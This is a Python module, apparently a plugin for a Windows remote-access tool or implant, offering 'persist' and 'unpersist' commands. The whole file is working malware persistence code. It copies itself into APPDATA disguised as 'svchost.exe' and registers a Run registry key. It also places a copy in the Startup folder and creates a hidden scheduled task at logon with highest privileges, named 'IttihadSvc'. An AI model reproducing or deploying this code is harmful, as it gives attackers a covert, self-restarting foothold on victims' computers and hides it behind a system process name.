import os, sys, shutil, winreg, subprocess

NAME = "persistence"
_HIDE = 0x08000000
_TASK = "IttihadSvc"
_RUN_NAME = "IttihadSvc"


def _self_path():
    return os.path.abspath(sys.executable if getattr(sys, "frozen", False) else sys.argv[0])


def _copy_target():
    target = os.path.join(os.environ.get("APPDATA", "."), "Microsoft", "Windows", "svchost.exe")
    path = _self_path()
    try:
        os.makedirs(os.path.dirname(target), exist_ok=True)
        if path.lower() != target.lower():
            if os.path.exists(target):
                try:
                    os.chmod(target, 0o777)
                except Exception:
                    pass
                try:
                    os.remove(target)
                except Exception:
                    target = os.path.join(os.environ.get("APPDATA", "."), "Microsoft", "Windows", "svchost2.exe")
            shutil.copy2(path, target)
    except Exception:
        target = path
    return target


def _run_key(target):
    try:
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run")
        winreg.SetValueEx(key, _RUN_NAME, 0, winreg.REG_SZ, f'"{target}"')
        winreg.CloseKey(key)
        return True
    except Exception:
        return False


def _startup(target):
    try:
        folder = os.path.join(os.environ["APPDATA"], r"Microsoft\Windows\Start Menu\Programs\Startup")
        os.makedirs(folder, exist_ok=True)
        dst = os.path.join(folder, "svchost.exe")
        if os.path.abspath(dst).lower() != os.path.abspath(target).lower():
            shutil.copy2(target, dst)
        return True
    except Exception:
        return False


def _scheduled(target):
    try:
        tr = f'"{target}"'
        r = subprocess.run(["schtasks", "/Create", "/TN", _TASK, "/TR", tr, "/SC", "ONLOGON", "/RL", "HIGHEST", "/F"],
                           capture_output=True, timeout=20, creationflags=_HIDE)
        if r.returncode == 0:
            return True
        r = subprocess.run(["schtasks", "/Create", "/TN", _TASK, "/TR", tr, "/SC", "ONLOGON", "/F"],
                           capture_output=True, timeout=20, creationflags=_HIDE)
        return r.returncode == 0
    except Exception:
        return False


def install(args):
    modes = set(" ".join(args or []).lower().replace(",", " ").split()) or {"all"}
    target = _copy_target()
    done = []
    if "all" in modes or "run" in modes:
        if _run_key(target):
            done.append("run-key")
    if "all" in modes or "startup" in modes:
        if _startup(target):
            done.append("startup")
    if "all" in modes or "task" in modes:
        if _scheduled(target):
            done.append("scheduled-task")
    if not done:
        return "[!] persistence failed"
    return f"[+] persisted ({', '.join(done)}) -> {target}"


def uninstall(args):
    done = []
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        try:
            winreg.DeleteValue(key, _RUN_NAME)
            done.append("run-key")
        finally:
            winreg.CloseKey(key)
    except Exception:
        pass
    for p in (os.path.join(os.environ.get("APPDATA", ""), r"Microsoft\Windows\Start Menu\Programs\Startup\svchost.exe"),
              os.path.join(os.environ.get("APPDATA", ""), r"Microsoft\Windows\svchost.exe")):
        try:
            if os.path.isfile(p):
                os.remove(p)
                done.append(os.path.basename(p))
        except Exception:
            pass
    try:
        r = subprocess.run(["schtasks", "/Delete", "/TN", _TASK, "/F"], capture_output=True, timeout=20, creationflags=_HIDE)
        if r.returncode == 0:
            done.append("scheduled-task")
    except Exception:
        pass
    return ("[+] removed: " + ", ".join(done)) if done else "[~] nothing to remove"


COMMANDS = {"persist": install, "unpersist": uninstall}
